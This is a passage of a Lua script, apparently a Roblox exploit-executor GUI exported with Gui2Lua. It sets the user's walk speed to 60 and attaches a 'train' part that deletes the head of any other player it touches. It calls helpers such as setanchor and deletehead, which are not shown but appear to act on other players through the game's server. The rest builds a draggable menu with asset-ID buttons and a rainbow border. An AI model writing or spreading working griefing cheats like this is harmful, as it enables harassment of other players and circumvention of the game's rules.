				syncmeshid(trainpart, "2231280549")
			end)
			spawn(function()
				syncmeshtexture(trainpart, "2231280614")
			end)
			spawn(function()
				setanchor(trainpart, false)
			end)
			spawn(function()
				game.Players.LocalPlayer.Character.Humanoid.WalkSpeed = 60
			end)
	
	
			spawn(function()
				createspotlight(torso)
			end)
			spawn(function()
				synclighting(torso, 100)
			end)
	
			for _, v in ipairs(char:GetChildren()) do
				if v:IsA("BasePart") or v:IsA("MeshPart") then
					spawn(function()
						v.Anchored = false
					end)
				end
			end
	
	
			spawn(function()
				synctrans(smoke, 1)
			end)
			spawn(function()
				setweld(smoke, torso, smoke)
			end)
			spawn(function() 
				addSmoke(smoke, Color3.fromRGB(30, 30, 30), 5)
			end)
			spawn(function()
				setanchor(smoke,false)
			end)
			spawn(function()
				setcollision(smoke, false) smoke.CanCollide = false
			end)
			function sound(id) s = Instance.new("Sound",workspace); s.SoundId = "rbxassetid://"..id; s.Volume = 1 end
	
	
			xd()
	
	
	
			debounce = {}
	
	
			trainpart.Touched:Connect(function(p)
	
	
	
				local model = p:FindFirstAncestorOfClass("Model")
	
	
	
				if not model then
	
	
					return
	
	
				end
	
	
	
				local hum = model:FindFirstChildOfClass("Humanoid")
	
	
	
				if not hum then
	
	
					return
	
	
				end
	
	
	
				local players = game.Players:GetPlayerFromCharacter(model)
	
	
	
				if not players then
	
	
					return
	
	
				end
	
	
				if players == player then
	
	
					return
	
	
				end
	
	
	
	
	
	
				if model:FindFirstChild("Head") then
	
	
					deletehead(model.Head)
	
	
				end
	
	
	
				sound(475073913)
	
	
				s:Play()
	
	
	
			end)
	
	
		end)
	end)
end;
task.spawn(C_8f);
-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
local function C_95()
local script = G2L["95"];
	script.Parent.MouseButton1Click:Connect(function()
		script.Parent.Parent.Parent.Parent.main.TextBox.Text = "74695241693105"
	end)
end;
task.spawn(C_95);
-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
local function C_97()
local script = G2L["97"];
	script.Parent.MouseButton1Click:Connect(function()
		script.Parent.Parent.Parent.Parent.main.TextBox.Text = "135803844259408"
	end)
end;
task.spawn(C_97);
-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
local function C_99()
local script = G2L["99"];
	script.Parent.MouseButton1Click:Connect(function()
		script.Parent.Parent.Parent.Parent.main.TextBox.Text = "94617537741176"
	end)
end;
task.spawn(C_99);
-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
local function C_9b()
local script = G2L["9b"];
	script.Parent.MouseButton1Click:Connect(function()
		script.Parent.Parent.Parent.Parent.main.TextBox.Text = "94772004123928"
	end)
end;
task.spawn(C_9b);
-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
local function C_9d()
local script = G2L["9d"];
	script.Parent.MouseButton1Click:Connect(function()
		script.Parent.Parent.Parent.Parent.main.TextBox.Text = "110039808033753"
	end)
end;
task.spawn(C_9d);
-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
local function C_9f()
local script = G2L["9f"];
	script.Parent.MouseButton1Click:Connect(function()
		script.Parent.Parent.Parent.Parent.main.TextBox.Text = "18889618673"
	end)
end;
task.spawn(C_9f);
-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
local function C_a1()
local script = G2L["a1"];
	script.Parent.MouseButton1Click:Connect(function()
		script.Parent.Parent.Parent.Parent.main.TextBox.Text = "107291373883291"
	end)
end;
task.spawn(C_a1);
-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
local function C_a3()
local script = G2L["a3"];
	script.Parent.MouseButton1Click:Connect(function()
		script.Parent.Parent.Parent.Parent.main.TextBox.Text = "129236749263692"
	end)
end;
task.spawn(C_a3);
-- StarterGui.ScreenGui.Frame.LocalScript
local function C_a4()
local script = G2L["a4"];
	local UserInputService = game:GetService("UserInputService")
	local frame = script.Parent
	local gui = frame.Parent -- The ScreenGui
	
	-- Define your UI elements here based on the image you provided
	local home = frame:WaitForChild("home")
	local main = frame:WaitForChild("main")
	local localplayer = frame:WaitForChild("localplayer")
	
	-- Define your buttons here
	local homeButton = frame:WaitForChild("homebutton")
	local mainButton = frame:WaitForChild("mainbutton")
	local localplayerButton = frame:WaitForChild("localplayerbutton")
	
	-- ==========================================
	-- 1. DRAGGING LOGIC
	-- ==========================================
	local dragging
	local dragInput
	local dragStart
	local startPos
	
	local function update(input)
		local delta = input.Position - dragStart
		frame.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
	end
	
	frame.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			dragging = true
			dragStart = input.Position
			startPos = frame.Position
	
			input.Changed:Connect(function()
				if input.UserInputState == Enum.UserInputState.End then
					dragging = false
				end
			end)
		end
	end)
	
	frame.InputChanged:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
			dragInput = input
		end
	end)
	
	UserInputService.InputChanged:Connect(function(input)
		if input == dragInput and dragging then
			update(input)
		end
	end)
	
	-- ==========================================
	-- 2. BUTTON SWITCHING LOGIC
	-- ==========================================
	
	-- Function to hide all menus
	local function hideAll()
		home.Visible = false
		main.Visible = false
		localplayer.Visible = false
	end
	
	-- Home Button Clicked
	homeButton.MouseButton1Click:Connect(function()
		hideAll()
		home.Visible = true
	end)
	
	-- Main Button Clicked
	mainButton.MouseButton1Click:Connect(function()
		hideAll()
		main.Visible = true
	end)
	
	-- Local Player Button Clicked
	localplayerButton.MouseButton1Click:Connect(function()
		hideAll()
		localplayer.Visible = true
	end)
	
	-- Optional: Set a default tab to be open when the game starts
	-- (e.g., show the main menu first)
	hideAll()
	home.Visible = true 
end;
task.spawn(C_a4);
-- StarterGui.ScreenGui.Frame.rainbowthingy
local function C_a5()
local script = G2L["a5"];
	local RunService = game:GetService("RunService")
	
	local frame = script.Parent
	local speed = 0.2 -- Adjust this to make the rainbow cycle faster or slower
	
	-- Automatically add a UIStroke if one doesn't already exist
	local uiStroke = frame:FindFirstChildOfClass("UIStroke")
	if not uiStroke then
		uiStroke = Instance.new("UIStroke")
		uiStroke.Thickness = 4
		uiStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
		uiStroke.Parent = frame
	end
	
	local hue = 0
	
	RunService.RenderStepped:Connect(function(deltaTime)
		-- Increment hue smoothly based on frame time and loop back at 1
		hue = (hue + deltaTime * speed) % 1
	
		-- Convert HSV to RGB and apply to the border
		local rainbowColor = Color3.fromHSV(hue, 1, 1)
		uiStroke.Color = rainbowColor
	end)
	
end;
task.spawn(C_a5);

return G2L["1"], require;
